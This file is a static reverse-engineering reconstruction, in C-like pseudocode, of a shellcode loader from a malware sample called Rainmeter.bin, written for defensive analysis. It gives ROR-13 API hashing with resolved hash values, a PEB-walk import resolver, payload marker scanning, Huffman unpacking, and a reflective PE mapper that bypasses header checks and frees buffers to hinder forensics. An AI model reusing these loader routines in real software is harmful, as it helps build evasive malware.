/* ============================================================================
 * Stage 3 Analytical Pseudocode (NON-COMPILABLE / READ-ONLY ANALYSIS)
 * Target:  Rainmeter.bin (542,948 B; PIC Shellcode [0x0000..0x0d3f] = 3,392 B)
 *          Compressed stream starts at marker p0 = 0x0d40 (len = 539,544 B)
 *          Unpacked headless PE Server64.dll = 672,256 B
 * Anchors: Shellcode prefix SHA-256:
 *          05e2ddb9a4cd2b9619051c89f9e95c7aa7b9c3c7c9a14ee2bdbaea0d2834a414
 *
 * Notice:  Static reverse-engineering reconstruction for defensive analysis.
 * ============================================================================ */

#include <stdint.h>
#include <stddef.h>

/* ----------------------------------------------------------------------------
 * [1] Case-Insensitive 32-bit ROR-13 Rolling Hash (Shellcode offset 0x071c)
 *     h_{t+1} = (ROR32(h_t, 13) + Upper(c_t)) mod 2^32
 *     H(M, F) = (h(M) + h(F)) mod 2^32
 * ---------------------------------------------------------------------------- */
static inline uint32_t ror32(uint32_t v, unsigned int n) {
    return (v >> n) | (v << (32U - n));
}

uint32_t ror13_upper_0x71c(const char *s) {
    uint32_t h = 0;
    while (*s != '\0') {
        uint8_t c = (uint8_t)(*s++);
        if (c >= 'a' && c <= 'z') {
            c = (uint8_t)(c - 0x20U);
        }
        h = ror32(h, 13) + (uint32_t)c;
    }
    return h;
}

/* [2] Import-Free PEB Module Walk API Resolver (Shellcode offset 0x0750)
 * Verified 6 target hashes resolved at 0x0a3f..0x0d19:
 *   0x06be59b3 -> ntdll.dll!ZwAllocateVirtualMemory   (0x0a3f)
 *   0xefd09c4d -> ntdll.dll!ZwProtectVirtualMemory    (0x0a49)
 *   0x1a150489 -> ntdll.dll!ZwFreeVirtualMemory       (0x0a56)
 *   0xf8b7108d -> kernel32.dll!LoadLibraryA           (0x0a64)
 *   0x88f6b891 -> kernel32.dll!GetProcAddress         (0x0a72)
 *   0x4b3153e0 -> ntdll.dll!RtlExitUserThread         (0x0d19)
 */
void *resolve_api_peb_ror13_0x750(uint32_t target_hash) {
    const PEB_LDR_DATA *ldr = read_peb_gs60()->Ldr;
    for (const LDR_ENTRY *m = ldr->InMemoryOrderHead; m != NULL; m = m->Next) {
        const IMAGE_EXPORT_DIRECTORY *exp = get_export_dir(m->DllBase);
        if (!exp) continue;

        const char *dll_name = (const char *)(m->DllBase + exp->Name);
        uint32_t h_mod = ror13_upper_0x71c(dll_name);

        for (uint32_t i = 0; i < exp->NumberOfNames; ++i) {
            const char *fn_name = (const char *)(m->DllBase + exp->AddressOfNames[i]);
            if ((uint32_t)(h_mod + ror13_upper_0x71c(fn_name)) == target_hash) {
                uint16_t ord = exp->AddressOfNameOrdinals[i];
                return m->DllBase + exp->AddressOfFunctions[ord];
            }
        }
    }
    return NULL;
}

/* ----------------------------------------------------------------------------
 * [3] 8-Byte Checksum Marker Scanner (Shellcode offset 0x0818)
 * Scans up to 512 KiB forward from return address for unique marker:
 *   B[0] == 0xFE, B[1] == 0xFA, B[7] == 0xFF, sum(B[0..7]) == 0x0708
 * Sample hit at p0 = 0x0d40: FE FA FF AE FF EE 77 FF
 *   followed by uint32_le compressed_len = 539,544 B (reaches EOF 0x848e4).
 * ---------------------------------------------------------------------------- */
const uint8_t *scan_huffman_marker_0x818(const uint8_t *start, size_t max_scan) {
    for (size_t off = 0; off + 12 <= max_scan; ++off) {
        const uint8_t *b = start + off;
        if (b[0] == 0xFE && b[1] == 0xFA && b[7] == 0xFF) {
            uint32_t s = 0;
            for (int i = 0; i < 8; ++i) s += b[i];
            if (s == 0x0708U) {
                return b;  /* marker matched -> payload stream begins at b + 12 */
            }
        }
    }
    return NULL;
}

/* ----------------------------------------------------------------------------
 * [4] Deterministic 12-Bit LUT Huffman Decompressor (Shellcode offset 0x049c)
 * Header layout (1,028 B starting at p0 + 12 = 0x0d4c):
 *   [0x000..0x3FF] 256 x uint32_be symbol frequencies f[0..255]
 *   [0x400..0x403] uint32_be unpacked length L_unp = 672,256 B
 * Conservation invariant verified: sum(f[0..255]) == L_unp == 672,256.
 * ---------------------------------------------------------------------------- */
size_t huffman_decode_12bit_lut_0x49c(const uint8_t *stream, uint8_t *out_buf) {
    uint32_t freq[256];
    for (int s = 0; s < 256; ++s) {
        freq[s] = read_u32_be(stream + s * 4);
    }
    uint32_t unpacked_len = read_u32_be(stream + 1024); /* 672,256 B */

    /* Build canonical prefix tree via deterministic min-heap (0x00a0 / 0x00ec)
     * and populate 4,096-entry 12-bit fast lookup table. */
    HuffNode root = build_min_heap_tree_0xa0_0xec(freq);
    HuffLutEntry lut12[4096];
    build_12bit_lut(root, lut12);

    /* MSB-first bitstream decoding, halting strictly once unpacked_len bytes emitted */
    BitReader br = bitreader_init(stream + 1028);
    for (uint32_t i = 0; i < unpacked_len; ++i) {
        uint16_t peek12 = bitreader_peek_msb(&br, 12);
        if (lut12[peek12].bit_len <= 12) {
            out_buf[i] = lut12[peek12].symbol;
            bitreader_consume(&br, lut12[peek12].bit_len);
        } else {
            out_buf[i] = walk_tree_slow_path(root, &br);
        }
    }
    return unpacked_len;
}

/* ----------------------------------------------------------------------------
 * [5] Headless Reflective PE Mapper (Shellcode offsets 0x0ae5 .. 0x0d17)
 * Deliberately skips DOS "MZ" check (first 60 B randomized: e1 6f 5d ad ...)
 * and PE "PE\0\0" check (zeroed to 00 00 00 00 at e_lfanew = 0x110).
 * ---------------------------------------------------------------------------- */
void reflective_map_headless_pe_0xae5(const uint8_t *raw_pe, size_t raw_size) {
    /* 1. Bypass MZ/PE magic validation; trust e_lfanew = 0x110 directly */
    uint32_t e_lfanew = read_u32_le(raw_pe + 0x3C);  /* 0x00000110 */
    const IMAGE_NT_HEADERS64 *nt = (const IMAGE_NT_HEADERS64 *)(raw_pe + e_lfanew);

    /* 2. Allocate SizeOfImage buffer and copy 5 sections (.text/.rdata/.data/.pdata/.reloc) */
    uint8_t *img = zw_allocate_virtual_memory(nt->OptionalHeader.SizeOfImage);
    copy_sections_by_table(img, raw_pe, nt);

    /* 3. Process base relocations (IMAGE_REL_BASED_DIR64 & HIGHLOW) */
    int64_t delta = (int64_t)((uintptr_t)img - nt->OptionalHeader.ImageBase);
    if (delta != 0) {
        apply_relocations(img, nt, delta);
    }

    /* 4. Resolve 24-DLL / 412-API Import Address Table via LoadLibraryA & GetProcAddress */
    resolve_iat_24_dlls(img, nt);

    /* 5. Set per-section RX/RW/R memory permissions via ZwProtectVirtualMemory */
    protect_sections(img, nt);

    /* 6. Release plaintext unpack buffer via ZwFreeVirtualMemory (0x0a56, anti-forensics) */
    zw_free_virtual_memory((void *)raw_pe);

    /* 7. Invoke Server64.dll entry point (RVA 0x8e7e0) with DLL_PROCESS_ATTACH */
    fn_DllMain ep = (fn_DllMain)(img + nt->OptionalHeader.AddressOfEntryPoint);
    ep(img, 1 /* DLL_PROCESS_ATTACH */, NULL);
}
